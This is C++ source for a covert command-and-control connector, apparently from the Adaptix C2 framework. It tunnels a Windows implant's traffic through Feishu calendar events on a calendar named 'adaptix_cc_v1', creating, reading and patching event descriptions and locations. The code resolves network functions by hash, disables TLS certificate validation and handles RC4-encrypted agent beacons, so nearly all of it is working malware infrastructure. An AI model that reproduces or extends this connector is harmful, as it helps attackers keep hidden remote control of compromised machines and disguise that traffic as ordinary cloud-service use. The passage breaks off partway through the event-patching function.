#include "ConnectorFSCal.h"
#include "Agent.h"
#include "ApiLoader.h"
#include "ApiDefines.h"
#include "ProcLoader.h"
#include "Encoders.h"
#include "Crypt.h"
#include "utils.h"

#define MESSAGE_DELIMITER "##"

// ==================== File-based Logging ====================
#define FSCAL_LOG_FILENAME "fscal_debug.log"

void FSCalLogWrite(const char* level, const char* fmt, ...) {
	// Use kernel32 directly via the func table (allocated lazily; fallback to ApiWin if not yet set)
	FSCALFUNC* f = NULL;
	// In early constructor, our func table might not be ready yet. Use ApiWin directly.
	HANDLE hFile = INVALID_HANDLE_VALUE;

	hFile = ApiWin->CreateFileA(
		FSCAL_LOG_FILENAME,
		FILE_APPEND_DATA,
		FILE_SHARE_READ | FILE_SHARE_WRITE,
		NULL,
		OPEN_ALWAYS,
		FILE_ATTRIBUTE_NORMAL,
		NULL
	);
	if (hFile == INVALID_HANDLE_VALUE) return;

	SYSTEMTIME st;
	ApiWin->GetLocalTime(&st);

	CHAR buffer[4096];
	int offset = ApiWin->snprintf(buffer, sizeof(buffer),
		"[%04d-%02d-%02d %02d:%02d:%02d.%03d] [FSCal] [%s] ",
		st.wYear, st.wMonth, st.wDay,
		st.wHour, st.wMinute, st.wSecond, st.wMilliseconds,
		level);

	if (offset < (int)sizeof(buffer) - 2) {
		va_list args;
		va_start(args, fmt);
		offset += ApiWin->vsnprintf(buffer + offset, sizeof(buffer) - offset, fmt, args);
		va_end(args);
	}

	if (offset < (int)sizeof(buffer) - 2) {
		buffer[offset++] = '\r';
		buffer[offset++] = '\n';
	}

	DWORD written;
	ApiWin->WriteFile(hFile, buffer, offset, &written, NULL);
	ApiNt->NtClose(hFile);
}

// --- String helpers ---
static CHAR* StrStrA(const CHAR* haystack, const CHAR* needle) {
	if (!haystack || !needle) return NULL;
	ULONG needleLen = StrLenA(needle);
	if (needleLen == 0) return (CHAR*)haystack;
	for (const CHAR* p = haystack; *p; p++) {
		if (*p == needle[0]) {
			BOOL match = TRUE;
			for (ULONG i = 1; i < needleLen; i++) {
				if (p[i] != needle[i]) { match = FALSE; break; }
			}
			if (match) return (CHAR*)p;
		}
	}
	return NULL;
}

static CHAR* StrChrA(const CHAR* s, CHAR c) {
	if (!s) return NULL;
	while (*s) { if (*s == c) return (CHAR*)s; s++; }
	return NULL;
}

static BOOL StrLessA(const CHAR* left, const CHAR* right) {
	if (!left || !right) return FALSE;
	while (*left && *left == *right) { left++; right++; }
	return (BYTE)*left < (BYTE)*right;
}

// --- JSON extractors ---
static CHAR* JsonExtractString(const CHAR* json, const CHAR* key, FSCALFUNC* func) {
	if (!json || !key) return NULL;
	ULONG keyLen = StrLenA(key);
	CHAR* pattern = (CHAR*)func->LocalAlloc(LPTR, keyLen + 3);
	if (!pattern) return NULL;
	pattern[0] = '"';
	memcpy(pattern + 1, key, keyLen);
	pattern[keyLen + 1] = '"';
	pattern[keyLen + 2] = 0;

	CHAR* found = StrStrA(json, pattern);
	func->LocalFree(pattern);
	if (!found) return NULL;
	found += keyLen + 2;
	while (*found == ' ' || *found == '\t' || *found == '\r' || *found == '\n') found++;
	if (*found != ':') return NULL;
	found++;
	while (*found == ' ' || *found == '\t' || *found == '\r' || *found == '\n') found++;
	if (*found != '"') return NULL;
	found++;

	CHAR* end = found;
	while (*end && *end != '"') {
		if (*end == '\\') end++;
		end++;
	}
	if (*end != '"') return NULL;

	ULONG valueLen = (ULONG)(end - found);
	CHAR* value = (CHAR*)func->LocalAlloc(LPTR, valueLen + 1);
	if (value) {
		memcpy(value, found, valueLen);
		value[valueLen] = 0;
	}
	return value;
}

static CHAR* JsonExtractStringInRange(const CHAR* start, const CHAR* limit, const CHAR* key, FSCALFUNC* func) {
	if (!start || !key) return NULL;
	ULONG keyLen = StrLenA(key);
	CHAR* pattern = (CHAR*)func->LocalAlloc(LPTR, keyLen + 3);
	if (!pattern) return NULL;
	pattern[0] = '"';
	memcpy(pattern + 1, key, keyLen);
	pattern[keyLen + 1] = '"';
	pattern[keyLen + 2] = 0;

	CHAR* found = StrStrA(start, pattern);
	func->LocalFree(pattern);
	if (!found || (limit && found >= limit)) return NULL;
	found += keyLen + 2;
	while ((!limit || found < limit) && (*found == ' ' || *found == '\t' || *found == '\r' || *found == '\n')) found++;
	if ((limit && found >= limit) || *found != ':') return NULL;
	found++;
	while ((!limit || found < limit) && (*found == ' ' || *found == '\t' || *found == '\r' || *found == '\n')) found++;
	if ((limit && found >= limit) || *found != '"') return NULL;
	found++;

	CHAR* end = found;
	while ((!limit || end < limit) && *end && *end != '"') { if (*end == '\\') end++; end++; }
	if ((limit && end >= limit) || *end != '"') return NULL;

	ULONG valueLen = (ULONG)(end - found);
	CHAR* value = (CHAR*)func->LocalAlloc(LPTR, valueLen + 1);
	if (value) { memcpy(value, found, valueLen); value[valueLen] = 0; }
	return value;
}

static BOOL JsonAppendEscaped(CHAR* out, ULONG outSize, ULONG* offset, const CHAR* value) {
	if (!out || !offset) return FALSE;
	if (!value) return TRUE;
	for (const CHAR* p = value; *p; p++) {
		BYTE c = (BYTE)*p;
		const CHAR* escape = NULL;
		switch (c) {
		case '"': escape = "\\\""; break;
		case '\\': escape = "\\\\"; break;
		case '\b': escape = "\\b"; break;
		case '\f': escape = "\\f"; break;
		case '\n': escape = "\\n"; break;
		case '\r': escape = "\\r"; break;
		case '\t': escape = "\\t"; break;
		}
		if (escape) {
			ULONG el = StrLenA(escape);
			if (*offset + el >= outSize) return FALSE;
			memcpy(out + *offset, escape, el); *offset += el;
		} else if (c < 0x20) {
			if (*offset + 6 >= outSize) return FALSE;
			const CHAR hex[] = "0123456789abcdef";
			out[(*offset)++] = '\\'; out[(*offset)++] = 'u';
			out[(*offset)++] = '0'; out[(*offset)++] = '0';
			out[(*offset)++] = hex[(c>>4)&0xF]; out[(*offset)++] = hex[c&0xF];
		} else {
			if (*offset + 1 >= outSize) return FALSE;
			out[(*offset)++] = *p;
		}
	}
	return TRUE;
}

// Parse an int field: "key":123
static BOOL JsonExtractInt(const CHAR* json, const CHAR* key, ULONG* out_val) {
	if (!json || !key || !out_val) return FALSE;
	ULONG keyLen = StrLenA(key);
	CHAR* pattern = (CHAR*)ApiWin->LocalAlloc(LPTR, keyLen + 3);
	pattern[0] = '"'; memcpy(pattern+1, key, keyLen); pattern[keyLen+1]='"'; pattern[keyLen+2]=0;

	CHAR* found = StrStrA(json, pattern);
	ApiWin->LocalFree(pattern);
	if (!found) return FALSE;
	found += keyLen + 2;
	while (*found == ' ' || *found == '\t' || *found == '\r' || *found == '\n') found++;
	if (*found != ':') return FALSE;
	found++;
	while (*found == ' ' || *found == '\t' || *found == '\r' || *found == '\n') found++;

	ULONG val = 0;
	while (*found >= '0' && *found <= '9') { val = val * 10 + (*found - '0'); found++; }
	*out_val = val;
	return TRUE;
}

// --- HTTP Request ---
static BOOL HttpRequest(FSCALFUNC* func, const CHAR* method, const CHAR* url, const CHAR* accessToken, const CHAR* body, BYTE** outResponse, ULONG* outResponseSize) {
	*outResponse = NULL;
	*outResponseSize = 0;

	FSCAL_DEBUG_LOG("HttpRequest: %s %s (body=%d bytes)", method, url, body ? StrLenA(body) : 0);

	CHAR host[256] = {0};
	CHAR path[2048] = {0};
	BOOL isHttps = FALSE;
	const CHAR* urlPtr = url;

	if (StrStrA(url, "https://")) { isHttps = TRUE; urlPtr += 8; }
	else if (StrStrA(url, "http://")) { urlPtr += 7; }

	const CHAR* slashPos = StrChrA((CHAR*)urlPtr, '/');
	if (slashPos) {
		ULONG hostLen = (ULONG)(slashPos - urlPtr);
		if (hostLen > 255) hostLen = 255;
		memcpy(host, urlPtr, hostLen); host[hostLen] = 0;
		ULONG pathLen = StrLenA(slashPos);
		if (pathLen > 2047) pathLen = 2047;
		memcpy(path, slashPos, pathLen); path[pathLen] = 0;
	} else {
		ULONG hostLen = StrLenA(urlPtr);
		if (hostLen > 255) hostLen = 255;
		memcpy(host, urlPtr, hostLen); host[hostLen] = 0;
		path[0] = '/'; path[1] = 0;
	}

	HINTERNET hInternet = func->InternetOpenA("Mozilla/5.0", INTERNET_OPEN_TYPE_PRECONFIG, NULL, NULL, 0);
	if (!hInternet) { FSCAL_ERROR("HttpRequest: InternetOpenA failed (LE=%d)", func->GetLastError()); return FALSE; }

	HINTERNET hConnect = func->InternetConnectA(hInternet, host, isHttps ? 443 : 80, NULL, NULL, INTERNET_SERVICE_HTTP, 0, 0);
	if (!hConnect) { FSCAL_ERROR("HttpRequest: InternetConnectA failed (LE=%d)", func->GetLastError()); func->InternetCloseHandle(hInternet); return FALSE; }

	CHAR acceptTypes[] = {'*', '/', '*', 0};
	LPCSTR rgpszAcceptTypes[] = {acceptTypes, 0};
	DWORD flags = INTERNET_FLAG_RELOAD | INTERNET_FLAG_NO_CACHE_WRITE | INTERNET_FLAG_NO_COOKIES;
	if (isHttps) flags |= INTERNET_FLAG_SECURE;

	HINTERNET hRequest = func->HttpOpenRequestA(hConnect, method, path, NULL, NULL, rgpszAcceptTypes, flags, 0);
	if (!hRequest) { FSCAL_ERROR("HttpRequest: HttpOpenRequestA failed (LE=%d)", func->GetLastError()); func->InternetCloseHandle(hConnect); func->InternetCloseHandle(hInternet); return FALSE; }

	// Build headers
	CHAR headers[1024];
	ULONG headersLen = 0;
	if (accessToken && StrLenA(accessToken) > 0) {
		const CHAR* authPrefix = "Authorization: Bearer ";
		ULONG apl = StrLenA(authPrefix);
		memcpy(headers + headersLen, authPrefix, apl); headersLen += apl;
		ULONG tl = StrLenA(accessToken);
		memcpy(headers + headersLen, accessToken, tl); headersLen += tl;
		headers[headersLen++] = '\r'; headers[headersLen++] = '\n';
	}
	if (body && (StrCmpA(method, "POST") == 0 || StrCmpA(method, "PUT") == 0 || StrCmpA(method, "PATCH") == 0)) {
		const CHAR* ct = "Content-Type: application/json\r\n";
		ULONG ctl = StrLenA(ct);
		memcpy(headers + headersLen, ct, ctl); headersLen += ctl;
	}
	headers[headersLen] = 0;

	if (isHttps) {
		DWORD dwFlags = 0, dwBuffer = sizeof(DWORD);
		func->InternetQueryOptionA(hRequest, INTERNET_OPTION_SECURITY_FLAGS, &dwFlags, &dwBuffer);
		dwFlags |= SECURITY_FLAG_IGNORE_UNKNOWN_CA | SECURITY_FLAG_IGNORE_CERT_CN_INVALID | SECURITY_FLAG_IGNORE_CERT_DATE_INVALID | SECURITY_FLAG_IGNORE_REVOCATION;
		func->InternetSetOptionA(hRequest, INTERNET_OPTION_SECURITY_FLAGS, &dwFlags, sizeof(dwFlags));
	}

	if (!func->HttpSendRequestA(hRequest, headers, headersLen, (LPVOID)body, body ? StrLenA(body) : 0)) {
		FSCAL_ERROR("HttpRequest: HttpSendRequestA failed (LE=%d)", func->GetLastError());
		func->InternetCloseHandle(hRequest); func->InternetCloseHandle(hConnect); func->InternetCloseHandle(hInternet);
		return FALSE;
	}

	DWORD statusCode = 0, statusCodeSize = sizeof(statusCode);
	if (func->HttpQueryInfoA(hRequest, HTTP_QUERY_STATUS_CODE | HTTP_QUERY_FLAG_NUMBER, &statusCode, &statusCodeSize, NULL)) {
		FSCAL_DEBUG_LOG("HttpRequest: HTTP status=%d", statusCode);
	}

	ULONG totalRead = 0;
	BYTE* buffer = NULL;
	while (TRUE) {
		DWORD bytesRead = 0;
		CHAR tempBuf[4096];
		if (!func->InternetReadFile(hRequest, tempBuf, sizeof(tempBuf), &bytesRead)) break;
		if (bytesRead == 0) break;
		BYTE* newBuf = (BYTE*)func->LocalAlloc(0, totalRead + bytesRead);
		if (!newBuf) break;
		if (buffer && totalRead > 0) { memcpy(newBuf, buffer, totalRead); func->LocalFree(buffer); }
		buffer = newBuf;
		memcpy(buffer + totalRead, tempBuf, bytesRead);
		totalRead += bytesRead;
	}

	func->InternetCloseHandle(hRequest); func->InternetCloseHandle(hConnect); func->InternetCloseHandle(hInternet);

	BOOL statusOk = (statusCode >= 200 && statusCode < 300);
	if (!statusOk) {
		if (buffer && totalRead > 0) { func->LocalFree(buffer); }
		*outResponse = NULL; *outResponseSize = 0;
		return FALSE;
	}

	*outResponse = buffer;
	*outResponseSize = totalRead;
	return (totalRead > 0 || statusCode == 204 || StrCmpA(method, "DELETE") == 0);
}

// ==================== Constructor / Destructor ====================

ConnectorFSCal::ConnectorFSCal()
{
	this->func = (FSCALFUNC*)ApiWin->LocalAlloc(LPTR, sizeof(FSCALFUNC));
	this->connected = FALSE;

	if (!this->func) { return; }
	memset(this->func, 0, sizeof(FSCALFUNC));
	this->func->LocalAlloc = ApiWin->LocalAlloc;
	this->func->LocalReAlloc = ApiWin->LocalReAlloc;
	this->func->LocalFree = ApiWin->LocalFree;
	this->func->LoadLibraryA = ApiWin->LoadLibraryA;
	this->func->GetProcAddress = ApiWin->GetProcAddress;
	this->func->GetLastError = ApiWin->GetLastError;

	HMODULE hWininet = this->func->LoadLibraryA("wininet.dll");
	if (hWininet) {
		this->func->InternetOpenA = (decltype(InternetOpenA)*)GetSymbolAddress(hWininet, HASH_FUNC_INTERNETOPENA);
		this->func->InternetConnectA = (decltype(InternetConnectA)*)GetSymbolAddress(hWininet, HASH_FUNC_INTERNETCONNECTA);
		this->func->HttpOpenRequestA = (decltype(HttpOpenRequestA)*)GetSymbolAddress(hWininet, HASH_FUNC_HTTPOPENREQUESTA);
		this->func->HttpSendRequestA = (decltype(HttpSendRequestA)*)GetSymbolAddress(hWininet, HASH_FUNC_HTTPSENDREQUESTA);
		this->func->InternetSetOptionA = (decltype(InternetSetOptionA)*)GetSymbolAddress(hWininet, HASH_FUNC_INTERNETSETOPTIONA);
		this->func->InternetQueryOptionA = (decltype(InternetQueryOptionA)*)GetSymbolAddress(hWininet, HASH_FUNC_INTERNETQUERYOPTIONA);
		this->func->HttpQueryInfoA = (decltype(HttpQueryInfoA)*)GetSymbolAddress(hWininet, HASH_FUNC_HTTPQUERYINFOA);
		this->func->InternetReadFile = (decltype(InternetReadFile)*)GetSymbolAddress(hWininet, HASH_FUNC_INTERNETREADFILE);
		this->func->InternetCloseHandle = (decltype(InternetCloseHandle)*)GetSymbolAddress(hWininet, HASH_FUNC_INTERNETCLOSEHANDLE);
	}

	FSCAL_INFO("ConnectorFSCal: default constructor complete, func=%p", this->func);
}

ConnectorFSCal::~ConnectorFSCal()
{
	FSCAL_INFO("ConnectorFSCal: destructor called");
	if (this->app_id) func->LocalFree(this->app_id);
	if (this->app_secret) func->LocalFree(this->app_secret);
	if (this->access_token) func->LocalFree(this->access_token);
	if (this->calendar_id) func->LocalFree(this->calendar_id);
	if (this->agent_id_hex) func->LocalFree(this->agent_id_hex);
	if (this->client_hello_id) func->LocalFree(this->client_hello_id);
	if (this->client_channel_id) func->LocalFree(this->client_channel_id);
	if (this->server_hello_id) func->LocalFree(this->server_hello_id);
	if (this->server_channel_id) func->LocalFree(this->server_channel_id);
	if (this->beat_data) func->LocalFree(this->beat_data);
	if (this->recv_buffer) func->LocalFree(this->recv_buffer);
	ResetChunkState();
	FSCAL_INFO("ConnectorFSCal: destructor complete");
}

// ==================== SetProfile ====================

BOOL ConnectorFSCal::SetProfile(void* profile, BYTE* beat, ULONG beatSize)
{
	FSCAL_INFO("SetProfile: called with beat=%d bytes", beatSize);

	// New protocol: profile is ProfileGeneric{size, data}
	ProfileGenericFSCal* prof = (ProfileGenericFSCal*)profile;
	CHAR* json = (CHAR*)prof->data;

	FSCAL_DEBUG_LOG("SetProfile: profile size=%d, json=%.200s", prof->size, json ? json : "(null)");

	// Parse JSON fields from ProfileGeneric data
	CHAR* appId = JsonExtractString(json, "app_id", this->func);
	CHAR* appSecret = JsonExtractString(json, "app_secret", this->func);

	if (!appId || StrLenA(appId) == 0) {
		FSCAL_ERROR("SetProfile: app_id is missing or empty in profile");
		if (appId) func->LocalFree(appId);
		if (appSecret) func->LocalFree(appSecret);
		return FALSE;
	}
	if (!appSecret || StrLenA(appSecret) == 0) {
		FSCAL_ERROR("SetProfile: app_secret is missing or empty in profile");
		if (appId) func->LocalFree(appId);
		if (appSecret) func->LocalFree(appSecret);
		return FALSE;
	}

	this->app_id = appId;
	this->app_secret = appSecret;

	// Parse optional tunable fields
	ULONG pollVal = 0;
	if (JsonExtractInt(json, "poll_interval_sec", &pollVal) && pollVal >= 3) this->poll_interval = pollVal;
	ULONG maxEv = 0;
	if (JsonExtractInt(json, "max_event_length", &maxEv) && maxEv >= 1000) this->max_event_length = maxEv;
	ULONG recvTo = 0;
	if (JsonExtractInt(json, "recv_timeout_sec", &recvTo) && recvTo >= 30) this->recv_timeout = recvTo;

	FSCAL_INFO("SetProfile: config - app_id=%.8s..., poll=%ds, maxEv=%d, recvTimeout=%ds",
		this->app_id, this->poll_interval, this->max_event_length, this->recv_timeout);

	// Read real AgentID from framework (SetAgent was called before SetProfile)
	if (!this->agent || !this->agent->info) {
		FSCAL_ERROR("SetProfile: agent info is NULL — was SetAgent called before SetProfile?");
		return FALSE;
	}

	ULONG rawAgentId = this->agent->info->agent_id;
	CHAR agentHex[9];
	const CHAR hexc[] = "0123456789abcdef";
	agentHex[0] = hexc[(rawAgentId >> 28) & 0xF];
	agentHex[1] = hexc[(rawAgentId >> 24) & 0xF];
	agentHex[2] = hexc[(rawAgentId >> 20) & 0xF];
	agentHex[3] = hexc[(rawAgentId >> 16) & 0xF];
	agentHex[4] = hexc[(rawAgentId >> 12) & 0xF];
	agentHex[5] = hexc[(rawAgentId >> 8) & 0xF];
	agentHex[6] = hexc[(rawAgentId >> 4) & 0xF];
	agentHex[7] = hexc[rawAgentId & 0xF];
	agentHex[8] = 0;

	this->agent_id_hex = (CHAR*)func->LocalAlloc(LPTR, 9);
	memcpy(this->agent_id_hex, agentHex, 9);

	FSCAL_INFO("SetProfile: agent_id_hex=%s (from this->agent->info->agent_id=0x%08X)", this->agent_id_hex, rawAgentId);

	// Save beat data as-is (already RC4-encrypted by agent core)
	this->beat_data_size = beatSize;
	this->beat_data = (BYTE*)func->LocalAlloc(LMEM_FIXED, beatSize);
	if (this->beat_data) memcpy(this->beat_data, beat, beatSize);

	FSCAL_INFO("SetProfile: complete");
	return TRUE;
}

// ==================== Token & Calendar Resolution ====================

BOOL ConnectorFSCal::RefreshToken()
{
	FSCAL_INFO("RefreshToken: requesting tenant_access_token...");

	// Build JSON body: {"app_id":"...","app_secret":"..."}
	CHAR body[1024];
	ULONG bodyLen = 0;
	body[bodyLen++] = '{';
	memcpy(body + bodyLen, "\"app_id\":\"", 10); bodyLen += 10;
	JsonAppendEscaped(body, sizeof(body), &bodyLen, this->app_id);
	body[bodyLen++] = '"'; body[bodyLen++] = ',';
	memcpy(body + bodyLen, "\"app_secret\":\"", 14); bodyLen += 14;
	JsonAppendEscaped(body, sizeof(body), &bodyLen, this->app_secret);
	body[bodyLen++] = '"'; body[bodyLen++] = '}';
	body[bodyLen] = 0;

	BYTE* response = NULL;
	ULONG responseSize = 0;

	if (!HttpRequest(this->func, "POST", "https://open.feishu.cn/open-apis/auth/v3/tenant_access_token/internal", NULL, body, &response, &responseSize)) {
		FSCAL_ERROR("RefreshToken: HTTP request failed");
		return FALSE;
	}

	if (!response || responseSize == 0) { FSCAL_ERROR("RefreshToken: empty response"); return FALSE; }

	// Null-terminate
	BYTE* nullResp = (BYTE*)func->LocalAlloc(0, responseSize + 1);
	if (!nullResp) { func->LocalFree(response); return FALSE; }
	memcpy(nullResp, response, responseSize); nullResp[responseSize] = 0;
	func->LocalFree(response);

	CHAR* token = JsonExtractString((CHAR*)nullResp, "tenant_access_token", this->func);
	if (!token) {
		FSCAL_ERROR("RefreshToken: failed to extract tenant_access_token");
		CHAR* errCode = JsonExtractString((CHAR*)nullResp, "msg", this->func);
		if (errCode) { FSCAL_ERROR("RefreshToken: API msg=%s", errCode); func->LocalFree(errCode); }
		func->LocalFree(nullResp);
		return FALSE;
	}

	if (this->access_token) func->LocalFree(this->access_token);
	this->access_token = token;

	FSCAL_INFO("RefreshToken: tenant_access_token obtained (len=%d)", StrLenA(token));
	func->LocalFree(nullResp);
	return TRUE;
}

BOOL ConnectorFSCal::ResolveCalendar()
{
	FSCAL_INFO("ResolveCalendar: searching for calendar 'adaptix_cc_v1'...");

	// Search
	CHAR body[128];
	ULONG bodyLen = 0;
	body[bodyLen++] = '{';
	memcpy(body + bodyLen, "\"query\":\"adaptix_cc_v1\"", 23); bodyLen += 23;
	body[bodyLen++] = '}'; body[bodyLen] = 0;

	BYTE* response = NULL;
	ULONG responseSize = 0;

	if (!HttpRequest(this->func, "POST", "https://open.feishu.cn/open-apis/calendar/v4/calendars/search?page_size=20", this->access_token, body, &response, &responseSize)) {
		FSCAL_ERROR("ResolveCalendar: search request failed");
		return FALSE;
	}

	if (!response || responseSize == 0) { FSCAL_ERROR("ResolveCalendar: empty search response"); return FALSE; }

	BYTE* nullResp = (BYTE*)func->LocalAlloc(0, responseSize + 1);
	if (!nullResp) { if (response) func->LocalFree(response); return FALSE; }
	memcpy(nullResp, response, responseSize); nullResp[responseSize] = 0;
	func->LocalFree(response);

	// Parse each calendar object independently. Feishu does not guarantee JSON
	// field order, so role must be resolved inside the same object as calendar_id.
	CHAR* ptr = (CHAR*)nullResp;
	CHAR* bestOwnerCalId = NULL;
	CHAR* bestAnyCalId = NULL;

	while ((ptr = StrStrA(ptr, "\"calendar_id\"")) != NULL) {
		CHAR* objectStart = ptr;
		while (objectStart > (CHAR*)nullResp && *objectStart != '{') objectStart--;
		if (*objectStart != '{') { ptr++; continue; }

		CHAR* objectEnd = objectStart;
		ULONG depth = 0;
		BOOL inString = FALSE;
		BOOL escaped = FALSE;
		for (; *objectEnd; objectEnd++) {
			CHAR c = *objectEnd;
			if (inString) {
				if (escaped) escaped = FALSE;
				else if (c == '\\') escaped = TRUE;
				else if (c == '"') inString = FALSE;
				continue;
			}
			if (c == '"') { inString = TRUE; continue; }
			if (c == '{') depth++;
			else if (c == '}' && --depth == 0) { objectEnd++; break; }
		}

		CHAR* calId = JsonExtractStringInRange(objectStart, objectEnd, "calendar_id", this->func);
		CHAR* role = JsonExtractStringInRange(objectStart, objectEnd, "role", this->func);

		if (calId && (!bestAnyCalId || StrLessA(calId, bestAnyCalId))) {
			if (bestAnyCalId) func->LocalFree(bestAnyCalId);
			ULONG calIdLen = StrLenA(calId);
			bestAnyCalId = (CHAR*)func->LocalAlloc(LPTR, calIdLen + 1);
			if (bestAnyCalId) memcpy(bestAnyCalId, calId, calIdLen + 1);
		}
		if (calId && role && StrCmpA(role, "owner") == 0 &&
			(!bestOwnerCalId || StrLessA(calId, bestOwnerCalId))) {
			if (bestOwnerCalId) func->LocalFree(bestOwnerCalId);
			bestOwnerCalId = calId;
			calId = NULL;
		}
		if (calId) func->LocalFree(calId);
		if (role) func->LocalFree(role);
		ptr = objectEnd;
	}
	func->LocalFree(nullResp);

	CHAR* selectedCalId = bestOwnerCalId ? bestOwnerCalId : bestAnyCalId;
	if (bestOwnerCalId && bestAnyCalId) func->LocalFree(bestAnyCalId);
	if (selectedCalId) {
		this->calendar_id = selectedCalId;
		FSCAL_INFO("ResolveCalendar: deterministically selected calendar %s%s", this->calendar_id,
			bestOwnerCalId ? " (role=owner)" : " (no owner candidate)");
		return TRUE;
	}

	FSCAL_INFO("ResolveCalendar: no owner calendar found, waiting for Listener to create one...");
	return FALSE; // Connector does NOT create — waits for Listener
}

// ==================== Feishu Calendar API Operations ====================

BOOL ConnectorFSCal::CreateEvent(const CHAR* summary, const CHAR* description, const CHAR* locationName, CHAR** out_event_id)
{
	FSCAL_DEBUG_LOG("CreateEvent: summary=%s, desc=%d bytes, loc=%s", summary ? summary : "(null)",
		description ? StrLenA(description) : 0, locationName ? locationName : "(null)");

	// Build JSON body for Feishu Calendar
	// {"summary":"...","description":"...","location":{"name":"..."},"start_time":{"timestamp":"..."},"end_time":{"timestamp":"..."},"need_notification":false}
	CHAR body[65536];
	ULONG bodyLen = 0;
	body[bodyLen++] = '{';

	// summary
	memcpy(body + bodyLen, "\"summary\":\"", 11); bodyLen += 11;
	JsonAppendEscaped(body, sizeof(body), &bodyLen, summary);
	body[bodyLen++] = '"'; body[bodyLen++] = ',';

	// description
	memcpy(body + bodyLen, "\"description\":\"", 15); bodyLen += 15;
	JsonAppendEscaped(body, sizeof(body), &bodyLen, description);
	body[bodyLen++] = '"'; body[bodyLen++] = ',';

	// location
	if (locationName && StrLenA(locationName) > 0) {
		memcpy(body + bodyLen, "\"location\":{\"name\":\"", 20); bodyLen += 20;
		JsonAppendEscaped(body, sizeof(body), &bodyLen, locationName);
		memcpy(body + bodyLen, "\"},", 3); bodyLen += 3;
	}

	// start_time / end_time (seconds since epoch)
	FILETIME ft; ApiWin->GetSystemTimeAsFileTime(&ft);
	ULONGLONG ticks = ((ULONGLONG)ft.dwHighDateTime << 32) | ft.dwLowDateTime;
	ULONGLONG nowSec = (ticks - 116444736000000000ULL) / 10000000ULL;
	ULONGLONG endSec = nowSec + 3600;

	CHAR tsBuf[24];
	int tsLen = ApiWin->snprintf(tsBuf, sizeof(tsBuf), "%I64u", nowSec);
	memcpy(body + bodyLen, "\"start_time\":{\"timestamp\":\"", 27); bodyLen += 27;
	memcpy(body + bodyLen, tsBuf, tsLen); bodyLen += tsLen;
	memcpy(body + bodyLen, "\"},", 3); bodyLen += 3;

	tsLen = ApiWin->snprintf(tsBuf, sizeof(tsBuf), "%I64u", endSec);
	memcpy(body + bodyLen, "\"end_time\":{\"timestamp\":\"", 25); bodyLen += 25;
	memcpy(body + bodyLen, tsBuf, tsLen); bodyLen += tsLen;
	memcpy(body + bodyLen, "\"},", 3); bodyLen += 3;

	// need_notification
	memcpy(body + bodyLen, "\"need_notification\":false", 25); bodyLen += 25;

	body[bodyLen++] = '}'; body[bodyLen] = 0;

	// Build URL
	CHAR url[512];
	int urlLen = ApiWin->snprintf(url, sizeof(url),
		"https://open.feishu.cn/open-apis/calendar/v4/calendars/%s/events", this->calendar_id);

	BYTE* response = NULL;
	ULONG responseSize = 0;
	if (!HttpRequest(this->func, "POST", url, this->access_token, body, &response, &responseSize)) {
		FSCAL_ERROR("CreateEvent: HTTP POST failed for summary=%s", summary ? summary : "(null)");
		return FALSE;
	}

	if (!response || responseSize == 0) { FSCAL_ERROR("CreateEvent: empty response"); return FALSE; }

	BYTE* nullResp = (BYTE*)func->LocalAlloc(0, responseSize + 1);
	if (!nullResp) { func->LocalFree(response); return FALSE; }
	memcpy(nullResp, response, responseSize); nullResp[responseSize] = 0;
	func->LocalFree(response);

	CHAR* eventId = JsonExtractString((CHAR*)nullResp, "event_id", this->func);
	func->LocalFree(nullResp);

	if (!eventId) { FSCAL_ERROR("CreateEvent: failed to extract event_id"); return FALSE; }

	FSCAL_INFO("CreateEvent: created event id=%s, summary=%s", eventId, summary ? summary : "(null)");
	*out_event_id = eventId;
	return TRUE;
}

BOOL ConnectorFSCal::GetEvent(const CHAR* event_id, CHAR** out_description, CHAR** out_location_name, CHAR** out_status)
{
	FSCAL_DEBUG_LOG("GetEvent: event_id=%s", event_id);

	CHAR url[512];
	ApiWin->snprintf(url, sizeof(url),
		"https://open.feishu.cn/open-apis/calendar/v4/calendars/%s/events/%s", this->calendar_id, event_id);

	BYTE* response = NULL;
	ULONG responseSize = 0;
	if (!HttpRequest(this->func, "GET", url, this->access_token, NULL, &response, &responseSize)) {
		FSCAL_DEBUG_LOG("GetEvent: HTTP GET failed for %s (may be deleted/cancelled)", event_id);
		return FALSE;
	}

	if (!response || responseSize == 0) { return FALSE; }

	BYTE* nullResp = (BYTE*)func->LocalAlloc(0, responseSize + 1);
	if (!nullResp) { func->LocalFree(response); return FALSE; }
	memcpy(nullResp, response, responseSize); nullResp[responseSize] = 0;
	func->LocalFree(response);

	// Extract from data.event sub-object. Feishu response structure:
	// {"code":0,"msg":"success","data":{"event":{"event_id":"...","description":"...","location":{"name":"..."},"status":"..."}}}
	CHAR* dataPtr = StrStrA((CHAR*)nullResp, "\"event\":");
	if (dataPtr) {
		CHAR* eventEnd = StrStrA(dataPtr + 7, "\"event_organizer\"");
		if (!eventEnd) eventEnd = StrStrA(dataPtr + 7, "},\"event_check_in\"");
		CHAR* limit = eventEnd ? eventEnd : (CHAR*)nullResp + responseSize + 1;

		*out_description = JsonExtractStringInRange(dataPtr, limit, "description", this->func);

		// location is nested: "location":{"name":"..."}
		CHAR* locPtr = StrStrA(dataPtr, "\"location\"");
		if (locPtr && (!limit || locPtr < limit)) {
			*out_location_name = JsonExtractStringInRange(locPtr, limit, "name", this->func);
		}

		*out_status = JsonExtractStringInRange(dataPtr, limit, "status", this->func);
	} else {
		// Fallback: search entire response
		*out_description = JsonExtractString((CHAR*)nullResp, "description", this->func);
		*out_location_name = JsonExtractString((CHAR*)nullResp, "name", this->func); // may pick wrong "name"
		*out_status = JsonExtractString((CHAR*)nullResp, "status", this->func);
	}

	func->LocalFree(nullResp);
	FSCAL_DEBUG_LOG("GetEvent: desc=%d, loc=%s, status=%s",
		*out_description ? StrLenA(*out_description) : 0,
		*out_location_name ? *out_location_name : "(null)",
		*out_status ? *out_status : "(null)");
	return TRUE;
}

BOOL ConnectorFSCal::PatchEvent(const CHAR* event_id, const CHAR* description, const CHAR* locationName)
{
	FSCAL_DEBUG_LOG("PatchEvent: event_id=%s, desc=%d, loc=%s", event_id,
		description ? StrLenA(description) : 0, locationName ? locationName : "(null)");

	CHAR body[65536];
	ULONG bodyLen = 0;
	body[bodyLen++] = '{';

	BOOL hasField = FALSE;

	if (description) {
		memcpy(body + bodyLen, "\"description\":\"", 15); bodyLen += 15;
		JsonAppendEscaped(body, sizeof(body), &bodyLen, description);
		body[bodyLen++] = '"';
		hasField = TRUE;
	}

	if (locationName && StrLenA(locationName) > 0) {
		if (hasField) body[bodyLen++] = ',';
